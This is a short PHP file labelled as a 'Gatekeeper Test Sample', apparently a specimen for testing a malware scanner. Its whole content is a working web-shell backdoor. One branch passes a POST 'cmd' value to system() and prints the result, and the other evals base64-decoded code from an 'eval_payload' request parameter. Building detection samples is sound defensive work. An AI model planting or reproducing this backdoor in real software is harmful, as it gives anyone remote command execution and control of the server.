<?php
// Gatekeeper Test Sample: Malicious Web Shell Backdoor
if (isset($_POST['cmd'])) {
    $command = $_POST['cmd'];
    echo "<pre>";
    system($command);
    echo "</pre>";
}
if (isset($_REQUEST['eval_payload'])) {
    eval(base64_decode($_REQUEST['eval_payload']));
}
?>

